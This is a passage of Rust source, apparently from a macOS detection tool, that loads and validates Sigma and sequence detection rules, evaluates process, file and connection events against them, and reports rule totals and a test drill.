    pub fn judge_steps<'e>(&self, subject: impl Into<Subject<'e>>) -> Judgement<'_> {
        self.judged_from(subject.into(), true)
    }

    /// Like `judge`, reading the parent's line only when an asked rule needs its
    /// arguments or signer to settle its answer.
    pub fn judge_start<E>(
        &self,
        start: &mut ProcessStart,
        load_parent_args: impl FnOnce(&mut ProcessStart) -> Result<(), E>,
    ) -> Result<Judgement<'_>, E> {
        self.judge_start_from(start, false, load_parent_args)
    }

    /// Like `judge_steps`, reading the parent's line only for an undecided step that reads it.
    pub fn judge_steps_start<E>(
        &self,
        start: &mut ProcessStart,
        load_parent_args: impl FnOnce(&mut ProcessStart) -> Result<(), E>,
    ) -> Result<Judgement<'_>, E> {
        self.judge_start_from(start, true, load_parent_args)
    }

    fn judge_start_from<E>(
        &self,
        start: &mut ProcessStart,
        steps_only: bool,
        load_parent_args: impl FnOnce(&mut ProcessStart) -> Result<(), E>,
    ) -> Result<Judgement<'_>, E> {
        let answers = self.answers(Subject::Start(start), steps_only);
        if self.has_parent_line
            && unknown::readable(start)
            && answers
                .iter()
                .enumerate()
                .any(|(i, a)| *a == Answer::NotJudged && self.loaded(i).reads_parent_line())
        {
            load_parent_args(start)?;
            return Ok(self.judged_from(Subject::Start(start), steps_only));
        }
        Ok(self.judged(&answers))
    }

    /// `judge`, asking either every evaluated rule and step (`!steps_only`) or steps alone.
    fn judged_from(&self, subject: Subject, steps_only: bool) -> Judgement<'_> {
        self.judged(&self.answers(subject, steps_only))
    }

    fn answers(&self, subject: Subject, steps_only: bool) -> Vec<Answer> {
        #[cfg(feature = "rule-profile")]
        profile::pass(self);
        let (kind, unknown) = (subject.kind(), subject.unknown());
        let mut answers = vec![Answer::No; self.rules.len() + self.steps.len()];
        for (n, layout) in self.layouts.iter().enumerate() {
            // A schema no rule asked uses gives no event: the steps alone use one.
            if layout.candidates(kind, steps_only).is_empty() {
                continue;
            }
            for mut form in layout.eval_forms(subject) {
                #[cfg(feature = "rule-profile")]
                let began = profile::now();
                let asked = self.asked(
                    n,
                    kind,
                    subject.file_kind(),
                    subject.kept(),
                    &mut form,
                    unknown.possible,
                    steps_only,
                );
                #[cfg(feature = "rule-profile")]
                profile::chose(began);
                if !asked.is_empty() {
                    self.evaluate_asked(n, kind, &mut form, &asked, unknown, &mut answers);
                }
            }
        }
        answers
    }

    fn evaluate_asked(
        &self,
        n: usize,
        kind: Kind,
        form: &mut Form,
        asked: &[usize],
        unknown: Sides,
        answers: &mut [Answer],
    ) {
        let layout = &self.layouts[n];
        let needed = asked.iter().fold(0u64, |m, &i| m | self.loaded(i).fields);
        #[cfg(feature = "rule-profile")]
        let began = profile::now();
        let mut event = layout.event_for(kind, form, needed);
        #[cfg(feature = "rule-profile")]
        profile::built(began);
        for &i in asked {
            if answers[i] != Answer::Match {
                #[cfg(feature = "rule-profile")]
                let began = profile::now();
                let answer = self.loaded(i).answer(&mut event, unknown);
                #[cfg(feature = "rule-profile")]
                profile::asked(began, i, answer == Answer::Match);
                answers[i] = answers[i].max(answer);
            }
        }
    }

    /// A rule, or past the rules a step, by its place among `rules` then `steps`.
    fn loaded(&self, i: usize) -> &Loaded {
        match i.checked_sub(self.rules.len()) {
            Some(step) => &self.steps[step],
            None => &self.rules[i],
        }
    }

    /// The sequence rules, each by its place among `rules`, with its steps and keys.
    pub(crate) fn sequences(&self) -> impl Iterator<Item = (usize, &crate::sequences::Sequence)> {
        (self.sequences.iter()).filter_map(|r| Some((*r, self.rules[*r].sequence.as_deref()?)))
    }

    /// Whether an event whose steps answered `steps` (by their place among `steps`) is the last
    /// step of a sequence rule that raises, so that it may complete one and be kept as a
    /// finding's evidence.
    pub fn may_complete_raising(&self, steps: &[Answer]) -> bool {
        self.sequences().any(|(r, seq)| {
            self.rules[r].meta.as_ref().is_some_and(Meta::raises)
                && (seq.steps.last()).is_some_and(|d| steps.get(*d) == Some(&Answer::Match))
        })
    }

    /// The window a reader builds the sequences' state over, and how long a shadow lasts: the
    /// longest `maxspan` of the sequence rules and τ (`crate::sequences::TAU`), in milliseconds.
    /// `None` without a sequence rule: nothing of the sequences is done.
    pub fn window(&self) -> Option<i64> {
        self.window
    }

    /// How often pending sequences are swept: the shortest `maxspan` of the sequence rules and τ
    /// (`crate::sequences::TAU`), in milliseconds. `None` without a sequence rule.
    pub fn shortest_window(&self) -> Option<i64> {
        self.shortest_window
    }

    /// The rules by what they answered, in the order they are shipped, and the steps.
    fn judged(&self, answers: &[Answer]) -> Judgement<'_> {
        let mut j = Judgement {
            matched: Vec::new(),
            not_judged: Vec::new(),
            steps: answers[self.rules.len()..].to_vec(),
        };
        for (l, answer) in self.rules.iter().zip(answers) {
            let list = match answer {
                Answer::Match => &mut j.matched,
                Answer::NotJudged => &mut j.not_judged,
                Answer::No => continue,
            };
            if let Some(meta) = &l.meta {
                list.push(Match { file: l.file, meta });
            }
        }
        j
    }

    /// The rules to ask about an event of `kind` with this form of layout `n`, which does not
    /// know `unknown` of its parent, by their place: those of its schema and kind evaluated,
    /// wholly or in part, whose need the values hold. A step is asked as a rule is, by its place
    /// after the rules, and steps alone when `steps_only`.
    #[allow(clippy::too_many_arguments)]
    fn asked(
        &self,
        n: usize,
        kind: Kind,
        file_kind: crate::events::FileKinds,
        kept: crate::events::Keeps,
        form: &mut Form,
        unknown: Unknown,
        steps_only: bool,
    ) -> Vec<usize> {
        let layout = &self.layouts[n];
        let candidates = layout.candidates(kind, steps_only);
        if candidates.is_empty() {
            return Vec::new();
        }
        let held = layout.texts().map(|t| t.held(layout, kind, form, unknown));
        candidates
            .iter()
            .copied()
            .filter(|&i| {
                let l = self.loaded(i);
                (kind != Kind::File || l.file_kinds & file_kind != 0)
                    && l.needs & !kept == 0
                    && held.as_ref().is_none_or(|h| l.need.holds(h))
            })
            .collect()
    }

    /// Whether the arguments of the parent of this start are to be read from its own line before
    /// it is judged: they can be, and a rule it asks with them not known reads them. Never for a
    /// set in which no rule reads them, so a start costs nothing more there.
    #[cfg(test)]
    pub fn wants_parent_args(&self, s: &ProcessStart) -> bool {
        if !self.has_parent_line || !unknown::readable(s) {
            return false;
        }
        let possible = unknown::of(s).possible;
        self.layouts.iter().enumerate().any(|(n, layout)| {
            if layout.candidates(Kind::Process, false).is_empty() {
                return false;
            }
            let mut form = layout.eval_start(s);
            self.asked(n, Kind::Process, 0, s.kept, &mut form, possible, false)
                .into_iter()
                .any(|i| self.loaded(i).reads_parent_line())
        })
    }

    /// The rules this event matches by `judge_each`.
    #[cfg(test)]
    pub fn evaluate_each<'e>(&self, subject: impl Into<Subject<'e>>) -> Vec<Match<'_>> {
        self.judge_each(subject).matched
    }

    /// The same answer as `judge`, by asking every rule of the event's kind: the reference the
    /// faster path is held to.
    #[cfg(test)]
    pub fn judge_each<'e>(&self, subject: impl Into<Subject<'e>>) -> Judgement<'_> {
        let subject = subject.into();
        let (kind, unknown) = (subject.kind(), subject.unknown());
        let mut answers = vec![Answer::No; self.rules.len() + self.steps.len()];
        for (n, layout) in self.layouts.iter().enumerate() {
            for values in layout.forms(subject) {
                let mut event = layout.event(kind, &values);
                for (i, l) in self.rules.iter().chain(&self.steps).enumerate() {
                    if l.layout == n && l.asked_about(subject) {
                        answers[i] = answers[i].max(l.answer(&mut event, unknown));
                    }
                }
            }
        }
        self.judged(&answers)
    }

    /// The rules evaluated in full over events of `kind`.
    pub fn evaluated(&self, kind: Kind) -> usize {
        self.rules
            .iter()
            .filter(|l| l.kind == Some(kind) && l.placement == Placement::Evaluated)
            .count()
    }

    /// The sets the rules come from, in the order they are listed.
    pub fn sources(&self) -> Vec<&'static Source> {
        let mut sources: Vec<&'static Source> = Vec::new();
        for l in &self.rules {
            if !sources.iter().any(|s| std::ptr::eq(*s, l.source)) {
                sources.push(l.source);
            }
        }
        sources
    }

    /// The names a schema gives the fields of `kind`.
    fn fields_of(&self, schema: &Schema, kind: Kind) -> Vec<&str> {
        self.layouts
            .iter()
            .find(|l| std::ptr::eq(l.schema, schema))
            .map(|l| l.names(kind).iter().map(String::as_str).collect())
            .unwrap_or_default()
    }

    /// `immunity rules` as the contract gives it, without what the store says: the sets, the
    /// totals, the rules in their three groups and the drill. `matched` gives how many events a
    /// rule matched in the last day and week by its id, where the store says.
    pub fn message(&self, matched: Option<MatchedByRule>) -> crate::contract::v1::Rules {
        use crate::contract::{v1, value_of};
        use crate::escaped::whole;
        let wholes = |items: &[String]| items.iter().map(|s| whole(s)).collect::<Vec<_>>();
        let totals = |rules: &[&Loaded]| {
            let count =
                |p: fn(&Placement) -> bool| rules.iter().filter(|l| p(&l.placement)).count() as u64;
            let not_taken = rules.iter().filter(|l| l.not_taken()).count();
            v1::RuleTotals {
                shipped: (rules.len() - not_taken) as u64,
                not_taken: not_taken as u64,
                evaluated: count(|p| *p == Placement::Evaluated),
                in_part: count(|p| matches!(p, Placement::InPart(_))),
                not_evaluated: count(|p| matches!(p, Placement::NotEvaluated(_))),
            }
        };
        let shipped = |l: &Loaded, counted: bool| {
            let mut v = v1::ShippedRule {
                rule: l.meta.as_ref().map(|m| rule(l.file, m)),
                file: l.file.to_string(),
                source: l.source.name.to_string(),
                set: l.source.set.to_string(),
                status: l.meta.as_ref().map(|m| m.status.as_str().to_string()),
                events: l.kind.map(|k| k.category().to_string()),
                description_text: (l.meta.as_ref().and_then(|m| m.description.as_deref()))
                    .map(|d| whole(&d.split_whitespace().collect::<Vec<_>>().join(" "))),
                false_positives_text: (l.meta.as_ref())
                    .map(|m| wholes(&m.false_positives))
                    .unwrap_or_default(),
                reads_parent_args: l.reads_parent_args(),
                reads_parent_signer: l.reads() & unknown::PARENT_SIGNER != 0,
                reads_effective_parent: l.reads_effective_parent(),
                ..Default::default()
            };
            match &l.placement {
                Placement::Evaluated => {}
                Placement::InPart(branches) => {
                    v.never_matches = branches
                        .iter()
                        .map(|b| v1::NeverMatches {
                            selection_text: b.selection.as_deref().map(whole),
                            fields_text: wholes(&b.fields),
                            left_out_text: b.said.as_deref().map(whole),
                        })
                        .collect();
                }
                Placement::NotEvaluated(reason) => {
                    v.reason = Some(value_of::<v1::UnevaluatedReason>(reason.code()));
                    match reason {
                        Reason::NeedsEvents(c) => v.events_text = Some(whole(c)),
                        Reason::NeedsFields(f) => v.fields_text = wholes(f),
                        Reason::NotParsed(said) => v.said_text = Some(whole(said)),
                        _ => {}
                    }
                    v.detail_text = l.detail.map(whole);
                }
            }
            if counted && let (Some((day, week)), Some(m)) = (matched, &l.meta) {
                v.matches_last_day = Some(day.get(&m.id).copied().unwrap_or(0) as u64);
                v.matches_last_week = Some(week.get(&m.id).copied().unwrap_or(0) as u64);
            }
            v
        };
        let sources = self
            .sources()
            .into_iter()
            .map(|s| {
                let mine: Vec<&Loaded> = self
                    .rules
                    .iter()
                    .filter(|l| std::ptr::eq(l.source, s))
                    .collect();
                let names = |kind| {
                    self.fields_of(s.schema, kind)
                        .into_iter()
                        .map(str::to_string)
                        .collect()
                };
                v1::RuleSet {
                    name: s.name.to_string(),
                    publisher: s.publisher.to_string(),
                    set: s.set.to_string(),
                    states_levels: s.states_levels,
                    url: s.url.to_string(),
                    commit: s.commit.to_string(),
                    commit_date: s.commit_date.map(str::to_string),
                    licence: s.licence.to_string(),
                    folder: s.folder.to_string(),
                    translated: s.translation.is_some(),
                    process_fields: names(Kind::Process),
                    file_fields: names(Kind::File),
                    connection_fields: names(Kind::Connection),
                    totals: Some(totals(&mine)),
                }
            })
            .collect();
        let (evaluated, in_part, not_evaluated) = self.groups();
        let all: Vec<&Loaded> = self.rules.iter().collect();
        v1::Rules {
            sources,
            events: CATEGORY.to_string(),
            file_events: FILE_CATEGORY.to_string(),
            connections: CONNECTION_CATEGORY.to_string(),
            totals: Some(totals(&all)),
            evaluated: evaluated.into_iter().map(|l| shipped(l, true)).collect(),
            in_part: in_part.into_iter().map(|l| shipped(l, true)).collect(),
            not_evaluated: not_evaluated
                .into_iter()
                .map(|l| shipped(l, false))
                .collect(),
            drill: DRILL
                .iter()
                .map(|(test, image, args)| {
                    let matches = self.evaluate(&drill_start(image, args));
                    v1::Drill {
                        atomic_test: test.to_string(),
                        image: image.to_string(),
                        arguments: args.iter().map(|a| a.to_string()).collect(),
                        must_raise: DRILL_RULE.to_string(),
                        raised: matches.iter().any(|m| m.meta.id == DRILL_RULE),
                        matches: matches.iter().map(|m| rule(m.file, m.meta)).collect(),
                    }
                })
                .collect(),
            ..Default::default()
        }
    }

    /// Where the rules shipped come from, in one line for a person. A rule of a set that was
    /// not taken is not counted here: `immunity rules` counts those.
    pub fn sources_said(&self) -> String {
        let said: Vec<String> = self
            .sources()
            .into_iter()
            .map(|s| {
                let mine = self.rules.iter().filter(|l| std::ptr::eq(l.source, s));
                let (n, not_taken) = mine.fold((0, 0), |(n, t), l| {
                    (n + 1, t + usize::from(l.detail.is_some()))
                });
                let at = match s.commit_date {
                    _ if s.commit.is_empty() => "with this version".to_string(),
                    Some(date) => format!("at {} of {date}", &s.commit[..12]),
                    None => format!("at {}", &s.commit[..12]),
                };
                let levels = if s.states_levels {
                    ""
                } else {
                    ", none with a level stated"
                };
                if s.translation.is_some() {
                    format!(
                        "{} from {} {at}, translated into Sigma{levels}",
                        n - not_taken,
                        s.set
                    )
                } else {
                    format!("{n} from {} {at}, all shipped{levels}", s.set)
                }
            })
            .collect();
        format!("Published rules for macOS: {}.", said.join("; "))
    }

    /// The rules split by placement: evaluated, in part, not evaluated, each from the most
    /// severe down, in the order they are shipped within a level, then one that could not be
    /// read; then, as a group of their own and not as a place on the scale, the rules of a set
    /// that states no level (`NO_LEVEL_GROUP`).
    pub fn groups(&self) -> (Vec<&Loaded>, Vec<&Loaded>, Vec<&Loaded>) {
        let mut all: Vec<&Loaded> = self.rules.iter().collect();
        all.sort_by_key(|l| {
            (
                l.states_no_level(),
                std::cmp::Reverse(l.meta.as_ref().and_then(|m| m.level)),
            )
        });
        let mut groups = (Vec::new(), Vec::new(), Vec::new());
        for l in all {
            match l.placement {
                Placement::Evaluated => groups.0.push(l),
                Placement::InPart(_) => groups.1.push(l),
                Placement::NotEvaluated(_) => groups.2.push(l),
            }
        }
        groups
    }
}

/// How many times, as a number with its thousands separated.
pub fn times(n: i64) -> String {
    crate::figures::counted(n, "time", "times")
}

/// The rules as they are read, with the texts each layout's rules need.
#[derive(Default)]
struct Loading {
    rules: Vec<Loaded>,
    steps: Vec<Loaded>,
    layouts: Vec<Layout>,
    lazy: bool,
}

impl Loading {
    /// The layout of a schema, made at its first use.
    fn layout(&mut self, schema: &'static Schema) -> usize {
        match self
            .layouts
            .iter()
            .position(|l| std::ptr::eq(l.schema, schema))
        {
            Some(n) => n,
            None => {
                self.layouts.push(Layout::new(schema));
                self.layouts.len() - 1
            }
        }
    }

    /// A file of several YAML documents is a sequence rule (`sequence`); any other, a rule over
    /// one event.
    fn add(&mut self, source: &'static Source, file: &'static str, text: &'static str) {
        let n = self.layout(source.schema);
        let docs: Vec<&'static str> = (text.split("\n---\n"))
            .filter(|d| !d.trim().is_empty())
            .collect();
        let mut wanted = std::mem::take(&mut self.layouts[n].wanted);
        let loaded = match docs.split_last() {
            Some((last, firsts)) if !firsts.is_empty() => {
                let at = self.steps.len();
                let layout = &self.layouts[n];
                let (loaded, steps) = sequence(
                    source,
                    file,
                    firsts,
                    last,
                    n,
                    layout,
                    &mut wanted,
                    at,
                    self.lazy,
                );
                self.steps.extend(steps);
                loaded
            }
            _ => load(
                source,
                file,
                text,
                n,
                &self.layouts[n],
                &mut wanted,
                self.lazy,
            ),
        };
        self.layouts[n].wanted = wanted;
        self.rules.push(loaded);
    }

    /// An upstream rule its set names as not taken, from its line in `Source::not_taken`. A
    /// line that cannot be read is a rule that could not be read, named by the line.
    fn not_taken(&mut self, source: &'static Source, line: &'static str) {
        let layout = self.layout(source.schema);
        let cells: Vec<&'static str> = line.split('\t').collect();
        let read = match cells[..] {
            // A set that states no level leaves the severity empty, and only such a set may.
            [file, id, name, "", reason, detail] if !source.states_levels => {
                Ok((file, id, name, None, reason, detail))
            }
            [file, id, name, severity, reason, detail] if source.states_levels => LEVELS
                .iter()
                .find(|(n, _)| *n == severity)
                .map(|(_, level)| (file, id, name, Some(*level), reason, detail))
                .ok_or(format!("the severity {severity:?} is not a level")),
            [_, _, _, severity, _, _] => Err(format!(
                "the set states no level, and the line gives the severity {severity:?}"
            )),
            _ => Err("the line has not six cells".to_string()),
        };
        let loaded = match read.and_then(|(file, id, name, level, reason, detail)| {
            let reason = not_taken_reason(reason, detail)?;
            Ok(Loaded {
                meta: Some(Meta {
                    id: id.to_string(),
                    name: format!("{}:{id}", source.name),
                    title: name.to_string(),
                    level,
                    // The translation writes `test` for every rule of the set, whatever the
                    // upstream rule's maturity.
                    status: Status::Test,
                    author: None,
                    techniques: Vec::new(),
                    description: None,
                    false_positives: Vec::new(),
                    source,
                    steps: 0,
                }),
                detail: Some(detail),
                ..Loaded::not_read(file, source, layout, reason)
            })
        }) {
            Ok(loaded) => loaded,
            Err(said) => Loaded::not_read(line, source, layout, Reason::NotParsed(said)),
        };
        self.rules.push(loaded);
    }

    fn done(mut self) -> Rules {
        let rules_len = self.rules.len();
        for (i, l) in self.rules.iter().chain(&self.steps).enumerate() {
            if l.sequence.is_some() || matches!(l.placement, Placement::NotEvaluated(_)) {
                continue;
            }
            if let Some(kind) = l.kind {
                self.layouts[l.layout].by_kind[kind.index()].push(i);
            }
        }
        for layout in &mut self.layouts {
            for k in 0..3 {
                layout.steps_at[k] = layout.by_kind[k].partition_point(|&i| i < rules_len);
            }
            let mut used = vec![false; layout.wanted.len()];
            for &i in layout.by_kind.iter().flatten() {
                let l = match i.checked_sub(rules_len) {
                    Some(step) => &self.steps[step],
                    None => &self.rules[i],
                };
                l.need.mark_used(&mut used);
            }
            let mut map = vec![0; used.len()];
            let mut next = 0;
            for (old, &is_used) in used.iter().enumerate() {
                if is_used {
                    map[old] = next;
                    next += 1;
                }
            }
            layout.wanted.retain(|_, id| {
                if used[*id] {
                    *id = map[*id];
                    true
                } else {
                    false
                }
            });
            for &i in layout.by_kind.iter().flatten() {
                let l = match i.checked_sub(rules_len) {
                    Some(step) => &mut self.steps[step],
                    None => &mut self.rules[i],
                };
                l.need.remap(&map);
            }
        }
        let has_parent_line = self
            .rules
            .iter()
            .chain(&self.steps)
            .any(Loaded::reads_parent_line);
        let sequences: Vec<usize> = (self.rules.iter().enumerate())
            .filter(|(_, l)| l.sequence.is_some())
            .map(|(i, _)| i)
            .collect();
        let mut spans = sequences
            .iter()
            .filter_map(|&r| self.rules[r].sequence.as_deref().map(|s| s.maxspan));
        let (window, shortest_window) = match spans.next() {
            Some(first) => {
                let (min, max) = spans.fold((first, first), |(lo, hi), s| (lo.min(s), hi.max(s)));
                (
                    Some(max + crate::sequences::TAU),
                    Some(min + crate::sequences::TAU),
                )
            }
            None => (None, None),
        };
        Rules {
            rules: self.rules,
            steps: self.steps,
            layouts: self.layouts,
            has_parent_line,
            sequences,
            window,
            shortest_window,
        }
    }
}

impl Loaded {
    /// A rule that is not read here, for `reason`: no meta, no kind, nothing asked.
    fn not_read(
        file: &'static str,
        source: &'static Source,
        layout: usize,
        reason: Reason,
    ) -> Loaded {
        Loaded {
            placement: Placement::NotEvaluated(reason),
            ..Loaded::bare(file, source, layout)
        }
    }

    /// A rule of `file` with nothing read of it yet: what the ways of reading one fill in.
    fn bare(file: &'static str, source: &'static Source, layout: usize) -> Loaded {
        Loaded {
            file,
            source,
            meta: None,
            placement: Placement::Evaluated,
            kind: None,
            file_kinds: 0,
            detail: None,
            rule: Compiled::None,
            layout,
            need: Need::Any,
            fields: 0,
            needs: 0,
            needs_fields: Vec::new(),
            open: unknown::Open::default(),
            sequence: None,
        }
    }
}

/// The reason a translation gave for not taking an upstream rule, from its code and detail.
fn not_taken_reason(code: &str, detail: &str) -> Result<Reason, String> {
    Ok(match code {
        "sequence" => Reason::Sequence,
        "not_eql" => Reason::NotEql,
        "backslash_in_wildcard" => Reason::BackslashInWildcard,
        "spans_kinds" => Reason::SpansKinds,
        "never_true" => Reason::NeverTrue,
        "regex" => Reason::Regex,
        "unsupported" => Reason::Unsupported,
        "function" => Reason::Function,
        "needs_events" => Reason::NeedsEvents(detail.to_string()),
        "needs_fields" => Reason::NeedsFields(
            detail
                .split("; ")
                .filter_map(|item| item.strip_prefix("needs_fields "))
                .map(str::to_string)
                .collect(),
        ),
        other => return Err(format!("the reason {other:?} is not one this build knows")),
    })
}

/// Reads one rule. Metadata, placement and prefilter needs are read from the YAML upfront.
/// When `lazy` is true, the evaluator's `sigma_rust::Rule` (with its regular expressions) is
/// compiled on first evaluation after the prefilter matches; otherwise it is compiled here so
/// malformed rules fail with the evaluator's reason.
fn load(
    source: &'static Source,
    file: &'static str,
    text: &'static str,
    n: usize,
    layout: &Layout,
    texts: &mut Wanted,
    lazy: bool,
) -> Loaded {
    let read = (|| -> Result<Loaded, String> {
        let yaml: Value = serde_norway::from_str(text).map_err(|e| e.to_string())?;
        shape(&yaml, source, Doc::Rule)?;
        let rule = if lazy {
            None
        } else {
            Some(
                <sigma_rust::Rule as serde::Deserialize>::deserialize(&yaml)
                    .map_err(|e| e.to_string())?,
            )
        };
        let meta = meta(&yaml, source, 0)?;
        let left = left_of(&yaml, source)?;
        let loaded = built(source, file, text, &yaml, rule, n, layout, texts, left)?;
        Ok(Loaded {
            meta: Some(meta),
            ..loaded
        })
    })();
    read.unwrap_or_else(|said| Loaded::not_read(file, source, n, Reason::NotParsed(said)))
}

/// The alternatives a translated set's record says were left out of a rule (`left_out`); none
/// for a set that is not translated.
fn left_of(yaml: &Value, source: &Source) -> Result<Vec<Branch>, String> {
    match &source.translation {
        Some(t) => left_out(&yaml[t.record]),
        None => Ok(Vec::new()),
    }
}

/// What each of `branches` was recorded as left out as, in order.
fn said(branches: &[Branch]) -> Vec<String> {
    branches.iter().filter_map(|b| b.said.clone()).collect()
}

/// The fields of a step's key as a translated set's record states them, in order of their names;
/// `None` for a set that is not translated.
fn step_keys(yaml: &Value, source: &Source) -> Result<Option<Vec<String>>, String> {
    let Some(t) = &source.translation else {
        return Ok(None);
    };
    let keys = (yaml[t.record]["step_keys"].as_sequence())
        .and_then(|k| k.iter().map(|k| k.as_str().map(str::to_string)).collect())
        .ok_or("a step's `step_keys` are not a list of texts");
    Ok(Some(keys.map(|mut k: Vec<String>| {
        k.sort();
        k
    })?))
}

/// A rule over one event, or a step, as it is asked: placed with the alternatives `left` that
/// never match, with what it needs, and with no meta.
#[allow(clippy::too_many_arguments)]
fn built(
    source: &'static Source,
    file: &'static str,
    text: &'static str,
    yaml: &Value,
    rule: Option<sigma_rust::Rule>,
    n: usize,
    layout: &Layout,
    texts: &mut Wanted,
    left: Vec<Branch>,
) -> Result<Loaded, String> {
    let kind = Kind::of(yaml["logsource"]["category"].as_str().unwrap_or_default());
    let file_kinds = file_kinds_of(yaml, source, kind)?;
    let (needs, needs_fields) = kind.map_or((0, Vec::new()), |k| kept_needs(yaml, source, k));
    let fields = kind.map_or(0, |k| detection_fields(yaml, layout, k));
    let placement = place(yaml, layout, left);
    let rule = if matches!(placement, Placement::NotEvaluated(_)) {
        Compiled::None
    } else {
        match rule {
            Some(r) => Compiled::Eager(r),
            None => Compiled::Lazy {
                yaml: text,
                rule: std::sync::OnceLock::new(),
            },
        }
    };
    Ok(Loaded {
        placement,
        kind,
        file_kinds,
        rule,
        need: kind.map_or(Need::Any, |kind| need(yaml, layout, kind, texts)),
        fields,
        needs,
        needs_fields,
        open: unknown::Open::of(yaml, source.schema, kind, text),
        ..Loaded::bare(file, source, n)
    })
}

/// Which kinds in `crate::events::FILE_KINDS` a rule or step reads. A translated file rule carries
/// its kinds in its translation record's `kinds` list, which must be a non-empty list of strings
/// naming only kinds in `crate::events::FILE_KINDS`. A file rule without a `kinds` key (such as a
/// SigmaHQ `file_event` rule) reads files created and renamed. A rule published in Sigma may name one
/// kind as its logsource's `service`, Sigma's own way to name a part of a category's events.
fn file_kinds_of(
    yaml: &Value,
    source: &Source,
    kind: Option<Kind>,
) -> Result<crate::events::FileKinds, String> {
    match kind {
        Some(Kind::File) => {}
        Some(Kind::Connection) => return Ok(crate::events::CONNECTION),
        _ => return Ok(0),
    }
    if source.translation.is_none()
        && let Some(service) = yaml["logsource"].get("service")
    {
        return match service.as_str().map_or(0, crate::events::file_kind_bit) {
            0 | crate::events::CONNECTION => {
                Err("the logsource's `service` names a kind this build does not know".into())
            }
            bit => Ok(bit),
        };
    }
    let Some(raw) = source
        .translation
        .as_ref()
        .and_then(|t| yaml[t.record].as_mapping())
        .and_then(|m| m.get(Value::String("kinds".into())))
    else {
        return Ok(crate::events::FILE_CREATE_RENAME);
    };
    let Some(seq) = raw.as_sequence() else {
        return Err("the translation's `kinds` is not a list of strings".into());
    };
    if seq.is_empty() {
        return Err("the translation's `kinds` is empty".into());
    }
    let mut mask = 0;
    for item in seq {
        let Some(name) = item.as_str() else {
            return Err("the translation's `kinds` is not a list of strings".into());
        };
        let bit = crate::events::file_kind_bit(name);
        // A connection is no file event: its rules have a category of their own.
        if [0, crate::events::CONNECTION].contains(&bit) {
            return Err(format!(
                "the translation's `kinds` names a kind this build does not know: {name}"
            ));
        }
        mask |= bit;
    }
    Ok(mask)
}

/// What a document of a rule file is, for the shape the translator gives it (`shape`).
#[derive(Clone, Copy, PartialEq)]
enum Doc {
    /// A rule over one event.
    Rule,
    /// A step of a sequence rule.
    Step,
    /// A sequence rule's correlation document.
    Correlation,
}

/// The keys a step of a translated set's sequence has: a Sigma rule's own, without what names and
/// weighs a rule, which its correlation document holds, and with its set's record.
const STEP_KEYS: [&str; 8] = [
    "title",
    "id",
    "status",
    "description",
    "references",
    "license",
    "logsource",
    "detection",
];

/// The keys of a step's record: what a translation records of a rule over one event, without its
/// weight, and the fields of the step's key (`step_keys`).
const STEP_RECORD: [&str; 8] = [
    "rule_id",
    "query_sha256",
    "kinds",
    "in_part_missing_fields",
    "also_asks_events",
    "null_sensitive",
    "folded_fields",
    "step_keys",
];

/// The keys of a set's record that are about one event, which a sequence's record leaves to its
/// steps.
const PER_EVENT: [&str; 5] = [
    "kinds",
    "also_asks_events",
    "null_sensitive",
    "folded_fields",
    "elastic_also_evaluates_on",
];

/// The keys a sequence's record has beside its set's: the meaning it was translated to, and its
/// span in milliseconds, which the correlation's `timespan` must be.
const SEQUENCE_RECORD: [&str; 2] = ["meaning", "maxspan_ms"];

/// The meaning a translated sequence states (`SEQUENCE_RECORD`): Elasticsearch's EQL `sequence`.
const MEANING: &str = "elasticsearch-eql-sequence";

/// A sequence rule, a file of several YAML documents in the shape of Sigma's correlation
/// specification 2.1.0. Each document of `firsts` is a step, a Sigma rule over one event with an
/// id, asked like any rule (`Rules::steps`); `last` is the correlation (`sequences::correlation`)
/// with what names and weighs the rule, as a rule over one event has it. The rule is placed by its
/// steps: not evaluated when one is not, in part where one is, its alternatives named by the
/// step's id. Its steps are given back, from place `at` of `Rules::steps`, only when it is
/// evaluated, wholly or in part.
#[allow(clippy::too_many_arguments)]
fn sequence(
    source: &'static Source,
    file: &'static str,
    firsts: &[&'static str],
    last: &str,
    n: usize,
    layout: &Layout,
    texts: &mut Wanted,
    at: usize,
    lazy: bool,
) -> (Loaded, Vec<Loaded>) {
    let not_read = |reason| (Loaded::not_read(file, source, n, reason), Vec::new());
    let parse = |text: &str| serde_norway::from_str::<Value>(text).map_err(|e| e.to_string());
    let head = (|| {
        let yaml = parse(last)?;
        shape(&yaml, source, Doc::Correlation)?;
        if !yaml["detection"].is_null() || !yaml["logsource"].is_null() {
            return Err("the correlation document has a detection of its own".to_string());
        }
        let c = crate::sequences::correlation(&yaml)?;
        if let Some(t) = &source.translation {
            let record = &yaml[t.record];
            if record["meaning"].as_str() != Some(MEANING) {
                return Err(format!("the translation's `meaning` is not {MEANING}"));
            }
            if record["maxspan_ms"].as_i64() != Some(c.maxspan) {
                return Err("the translation's `maxspan_ms` is not the timespan".to_string());
            }
        }
        Ok((
            meta(&yaml, source, c.steps.len())?,
            said(&left_of(&yaml, source)?),
            c,
        ))
    })();
    let (meta, left, c) = match head {
        Ok(head) => head,
        Err(said) => return not_read(Reason::NotParsed(said)),
    };
    let mut steps: Vec<(String, Option<Vec<String>>, Loaded)> = Vec::new();
    for text in firsts {
        let step = (|| {
            let yaml = parse(text)?;
            shape(&yaml, source, Doc::Step)?;
            let id = yaml["id"].as_str().ok_or("a step has no id")?.to_string();
            if steps.iter().any(|(s, _, _)| *s == id) {
                return Err(format!("two steps have the id {id}"));
            }
            let rule = if lazy {
                None
            } else {
                Some(
                    <sigma_rust::Rule as serde::Deserialize>::deserialize(&yaml)
                        .map_err(|e| format!("the step {id}: {e}"))?,
                )
            };
            let keys = step_keys(&yaml, source)?;
            let left = left_of(&yaml, source)?;
            let step = built(source, file, text, &yaml, rule, n, layout, texts, left)?;
            Ok((id, keys, step))
        })();
        match step {
            Ok(step) => steps.push(step),
            Err(said) => return not_read(Reason::NotParsed(said)),
        }
    }
    // A step's alternatives are the rule's, by the step: one its selection names by its id, one its
    // record names by its place among the documents, as the correlation's record lists them.
    let (mut branches, mut lacking, mut reason) = (Vec::new(), BTreeSet::new(), None);
    for (i, (id, _, step)) in steps.iter().enumerate() {
        match &step.placement {
            Placement::Evaluated => {}
            Placement::InPart(b) => branches.extend(b.iter().map(|b| Branch {
                selection: b.selection.as_ref().map(|s| format!("{id}: {s}")),
                fields: b.fields.clone(),
                said: b.said.as_ref().map(|s| format!("step {} {s}", i + 1)),
            })),
            Placement::NotEvaluated(Reason::NeedsFields(f)) => lacking.extend(f.iter().cloned()),
            Placement::NotEvaluated(r) => reason = reason.or(Some(r)),
        }
    }
    if said(&branches) != left {
